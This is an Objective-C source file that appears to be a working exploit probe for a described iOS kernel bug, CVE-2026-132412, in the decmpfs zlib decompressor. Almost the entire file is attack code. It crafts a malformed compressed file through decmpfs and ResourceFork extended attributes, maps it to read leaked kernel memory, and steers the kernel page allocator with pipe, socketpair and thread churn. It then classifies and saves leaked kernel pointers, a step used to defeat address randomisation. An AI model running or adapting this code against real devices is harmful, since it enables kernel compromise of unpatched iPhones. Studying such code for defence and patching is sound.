// ProbeDecmpfs.m
//
// CVE-2026-132412 — AppleFSCompressionTypeZlib is missing the per-chunk output
// size validation (fixed in iOS 27.2; this device is 27.0.1).
//
// v4: steering probes
//   p0   baseline 64 loops
//   p1a  pipe marker page churn — write one 16 KiB page of a recognisable
//        marker into a pipe, close it, see whether the next decode's leak
//        contains that marker (proves free-page -> decmpfs buffer path)
//   p1b  socketpair 64 KiB marker churn (same idea, four pages)
//   p2   thread churn 256 + 12 s wait (kernel stacks go to stack_free_list,
//        then stack_collect() kmem_free()s them back to the page pool)
//   p3   512-loop long run
// Samples that look interesting are saved as leak_<phase>_<it>.bin.

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <pthread.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <sys/socket.h>
#import "ProbeLog.h"
#import "Probes.h"

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];

static const char DEC_MARK[8] = { 'P','I','P','E','M','K','0','1' };

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

static int DecPtrClass(uint64_t q) {
    // 1: static-image candidate (0xfffffff0..0xfffffff3...)
    if (q >= 0xfffffff000000000ULL && q < 0xfffffff400000000ULL) return 1;
    // 3: kernel map
    if (q >= 0xfffffe0000000000ULL && q < 0xffffffe000000000ULL) return 3;
    // 2: heap — covers 0xffffffde.. through 0xfffffffe.. (kalloc, stacks, etc.)
    if (q >= 0xffffffde00000000ULL && q < 0xffffffff00000000ULL) return 2;
    return 0;
}

static int DecCountMarker(const uint8_t *p, size_t n) {
    int c = 0;
    for (size_t i = 0; i + 8 <= n; ) {
        if (memcmp(p + i, DEC_MARK, 8) == 0) { c++; i += 8; } else i++;
    }
    return c;
}

typedef struct {
    const char *phase;
    uint64_t  kern_total;
    uint64_t  marker_total;
    int       saved;
    int       best_i;
    uint64_t  best_nz;
    uint64_t  first_s, first_h, first_k;
} DecStats;

static void DecRounds(const char *phase, uint8_t *m, int nloops,
                      NSString *docs, DecStats *st) {
    for (int it = 0; it < nloops; it++) {
        madvise(m, DEC_SIZE, MADV_WILLNEED);
        volatile uint8_t touch = m[DEC_CHUNK];
        (void)touch;

        const uint8_t *leak = m + 16;
        size_t n = DEC_CHUNK - 16;
        uint64_t nz = 0, cs = 0, ch = 0, ck = 0;
        for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
        for (size_t k = 0; k + 8 <= n; k += 8) {
            uint64_t q; memcpy(&q, leak + k, 8);
            int c = DecPtrClass(q);
            if (c == 1) { cs++; if (!st->first_s) st->first_s = q; }
            else if (c == 2) { ch++; if (!st->first_h) st->first_h = q; }
            else if (c == 3) { ck++; if (!st->first_k) st->first_k = q; }
        }
        int mk = DecCountMarker(leak, n);

        int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
        int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);
        int own_fill = (leak[0] == 0xBB && leak[1] == 0xBB && leak[2] == 0xBB && leak[3] == 0xBB);

        [[ProbeLog shared] log:@"decmpfs: %s it=%d nz=%llu s=%llu h=%llu km=%llu mk=%d aa=%d bb=%d head=%08x",
            phase, it, (unsigned long long)nz, (unsigned long long)cs, (unsigned long long)ch,
            (unsigned long long)ck, mk, sanity_aa, sanity_bb,
            (unsigned)(leak[0] | leak[1]<<8 | leak[2]<<16 | leak[3]<<24)];

        if ((int)nz > (int)st->best_nz) { st->best_nz = nz; st->best_i = it; }
        st->kern_total += cs + ch + ck;
        st->marker_total += (uint64_t)mk;

        int interesting = (cs + ch + ck) > 0;
        int save = 0;
        if (mk > 0 && st->saved < 30) save = 1;
        if (interesting && st->saved < 20) save = 1;
        if ((!own_fill && nz > 256) && st->saved < 10) save = 1;
        if (save) {
            NSString *fn = [NSString stringWithFormat:@"leak_%s_%02d.bin", phase, it];
            NSData *d = [NSData dataWithBytes:leak length:n];
            if ([d writeToFile:[docs stringByAppendingPathComponent:fn] atomically:YES]) st->saved++;
        }

        msync(m, DEC_SIZE, MS_INVALIDATE);
    }
}

static void *DecThreadFn(void *arg) {
    (void)arg;
    for (int i = 0; i < 8; i++) {
        volatile int x = getpid(); (void)x;
        usleep(1000);
    }
    return NULL;
}

static void DecFillMarker(uint8_t *buf, size_t n) {
    for (size_t i = 0; i < n; i++) buf[i] = (uint8_t)DEC_MARK[i & 7];
}

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };

    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) {
        [[ProbeLog shared] log:@"decmpfs: open fail errno=%d(%s)", errno, strerror(errno)];
        return;
    }

    errno = 0;
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int e1 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(decmpfs) -> %d errno=%d(%s)", r1, e1, strerror(e1)];

    errno = 0;
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int e2 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(ResourceFork) -> %d errno=%d(%s)", r2, e2, strerror(e2)];

    errno = 0;
    int r3 = fchflags(fd, 0x20);
    int e3 = errno;
    [[ProbeLog shared] log:@"decmpfs: fchflags(UF_COMPRESSED) -> %d errno=%d(%s)", r3, e3, strerror(e3)];

    if (r1 != 0 || r2 != 0 || r3 != 0) {
        [[ProbeLog shared] log:@"decmpfs: SETUP FAILED — stop"];
        close(fd);
        return;
    }
    close(fd);

    fd = open(p, O_RDONLY);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: reopen fail errno=%d", errno]; return; }
    errno = 0;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    int re = errno;
    [[ProbeLog shared] log:@"decmpfs: read(%u) -> %zd errno=%d(%s)%s",
        DEC_SIZE, rn, re, strerror(re), (rn <= 0) ? "  PATCHED-or-rejected" : "  DECODER-ACCEPTED"];
    if (rn <= 0) {
        close(fd);
        [[ProbeLog shared] log:@"decmpfs: done (no leak on this build)"];
        return;
    }

    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) {
        [[ProbeLog shared] log:@"decmpfs: mmap fail errno=%d", errno];
        close(fd);
        return;
    }

    DecStats st;
    memset(&st, 0, sizeof st);
    st.best_i = -1;

    // p0: baseline
    DecRounds("p0", m, 64, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase p0 done kern=%llu mk=%llu saved=%d",
        (unsigned long long)st.kern_total, (unsigned long long)st.marker_total, st.saved];
    st.kern_total = 0; st.marker_total = 0; st.saved = 0;

    // p1a: pipe marker page churn (one 16 KiB page)
    {
        int pp[2];
        if (pipe(pp) == 0) {
            uint8_t *buf = malloc(65536);
            DecFillMarker(buf, 65536);
            ssize_t w = write(pp[1], buf, 16384);
            close(pp[1]); close(pp[0]);
            free(buf);
            [[ProbeLog shared] log:@"decmpfs: p1a pipe write=%zd (marker page freed)", w];
        } else {
            [[ProbeLog shared] log:@"decmpfs: p1a pipe fail errno=%d", errno];
        }
        DecRounds("p1a", m, 48, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase p1a done kern=%llu mk=%llu saved=%d",
            (unsigned long long)st.kern_total, (unsigned long long)st.marker_total, st.saved];
        st.kern_total = 0; st.marker_total = 0; st.saved = 0;
    }

    // p1b: socketpair 64 KiB marker churn
    {
        int sp[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) == 0) {
            int sz = 1 << 20;
            setsockopt(sp[0], SOL_SOCKET, SO_SNDBUF, &sz, sizeof sz);
            uint8_t *buf = malloc(65536);
            DecFillMarker(buf, 65536);
            ssize_t s = send(sp[0], buf, 65536, 0);
            close(sp[0]); close(sp[1]);
            free(buf);
            [[ProbeLog shared] log:@"decmpfs: p1b socketpair send=%zd (marker pages freed)", s];
        } else {
            [[ProbeLog shared] log:@"decmpfs: p1b socketpair fail errno=%d", errno];
        }
        DecRounds("p1b", m, 48, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase p1b done kern=%llu mk=%llu saved=%d",
            (unsigned long long)st.kern_total, (unsigned long long)st.marker_total, st.saved];
        st.kern_total = 0; st.marker_total = 0; st.saved = 0;
    }

    // p2: thread churn 256, wait 12 s for stack_collect
    {
        int made = 0;
        for (int i = 0; i < 256; i++) {
            pthread_t th;
            if (pthread_create(&th, NULL, DecThreadFn, NULL) == 0) { made++; pthread_join(th, NULL); }
        }
        [[ProbeLog shared] log:@"decmpfs: p2 spawned+joined %d threads, sleep 12s", made];
        sleep(12);
        DecRounds("p2", m, 64, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase p2 done kern=%llu mk=%llu saved=%d",
            (unsigned long long)st.kern_total, (unsigned long long)st.marker_total, st.saved];
        st.kern_total = 0; st.marker_total = 0; st.saved = 0;
    }

    // p3: long run
    DecRounds("p3", m, 512, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase p3 done kern=%llu mk=%llu saved=%d",
        (unsigned long long)st.kern_total, (unsigned long long)st.marker_total, st.saved];

    [[ProbeLog shared] log:@"decmpfs: summary first_s=0x%016llx first_h=0x%016llx first_k=0x%016llx",
        (unsigned long long)st.first_s, (unsigned long long)st.first_h, (unsigned long long)st.first_k];

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
